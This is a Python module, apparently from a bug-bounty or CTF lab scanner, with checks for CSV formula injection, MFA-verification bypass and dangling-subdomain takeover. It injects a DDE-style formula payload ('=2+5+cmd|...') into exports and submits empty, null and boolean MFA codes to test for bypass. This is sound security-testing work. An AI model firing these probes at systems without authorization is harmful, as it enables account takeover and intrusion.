"""Lab gaps round 6 (0.6.5): CSV/formula injection in exports, MFA
verification logic (empty/missing code accepted), dangling-subdomain
takeover fingerprints. Authorized-lab / in-scope use only; every
request goes through bugbounty's scope-enforcing client, probes capped,
no brute force (single wrong-code baseline + empty/missing variants).
"""
import re
import secrets

FLAG_RE = re.compile(r"\b(?:THM|HTB|FLAG|CTF)\{[^}\s]{3,80}\}")
FAIL_RE = re.compile(r"(?i)invalid|incorrect|failed|denied|unauthorized|required")


def csv_injection(client, submit_url, export_url, field="name"):
    """Store a formula canary via submit, then fetch the CSV export.
    Vulnerable if the cell is exported unescaped starting with =,+,-,@
    (spreadsheet formula execution on open). Safe export prefixes a
    quote/tab or strips the leading trigger."""
    canary = f"itachi{secrets.token_hex(3)}"
    payload = f"=2+5+cmd|'{canary}'!A1"
    client.request("POST", submit_url, data={field: payload})
    resp = client.request("GET", export_url)
    body = resp.text if resp is not None else ""
    # unescaped: formula at cell start (line start or after comma/quote)
    unescaped = bool(re.search(r'(?:^|[,\n"])\s*=' + r"2\+5\+cmd", body))
    escaped = ("'=" in body) or ('"=' not in body and canary in body
                                and not unescaped)
    return {"check_id": "csv-injection", "vulnerable": unescaped,
            "canary_in_export": canary in body, "escaped": bool(escaped),
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": ("formula cell exported unescaped (CSV injection)"
                         if unescaped else
                         "formula cell escaped/absent in export")}


def mfa_logic(client, url, field="code"):
    """MFA verify flaws: empty, missing, null or whitespace code
    accepted while a plain wrong code is rejected. No brute force."""
    wrong = client.request("POST", url, json={field: "999999-wrong"})
    wrong_body = wrong.text if wrong is not None else ""
    wrong_rejected = bool(wrong is None or wrong.status_code >= 400
                          or FAIL_RE.search(wrong_body))
    hits = []
    for label, payload in [("empty", {field: ""}),
                           ("missing", {}),
                           ("null", {field: None}),
                           ("whitespace", {field: "   "}),
                           ("boolean-true", {field: True})]:
        resp = client.request("POST", url, json=payload)
        body = resp.text if resp is not None else ""
        accepted = bool(resp is not None and resp.status_code in (200, 302, 303)
                        and not FAIL_RE.search(body) and body != wrong_body)
        if accepted and wrong_rejected:
            hits.append({"variant": label,
                         "flags": sorted(set(FLAG_RE.findall(body)))})
    return {"check_id": "mfa-logic", "vulnerable": bool(hits),
            "wrong_code_rejected": wrong_rejected, "hits": hits,
            "evidence": ("empty/missing MFA code accepted"
                         if hits else "all MFA bypass variants rejected")}


# Dangling CNAME takeover fingerprints (service error pages). Passive:
# one GET of the in-scope host, body match only — no claim attempt.
TAKEOVER_FINGERPRINTS = {
    "github-pages": "There isn't a GitHub Pages site here",
    "heroku": "No such app",
    "s3": "NoSuchBucket",
    "azure": "404 Web Site not found",
    "shopify": "Sorry, this shop is currently unavailable",
    "fastly": "Fastly error: unknown domain",
    "ghost": "The thing you were looking for is no longer here",
    "surge": "project not found",
}


def subdomain_takeover(client, url):
    resp = client.request("GET", url)
    body = resp.text if resp is not None else ""
    matched = [name for name, fp in TAKEOVER_FINGERPRINTS.items()
               if fp.lower() in body.lower()]
    return {"check_id": "subdomain-takeover", "vulnerable": bool(matched),
            "service_fingerprint": matched,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": (f"dangling-service fingerprint: {', '.join(matched)}"
                         if matched else "no takeover fingerprint")}
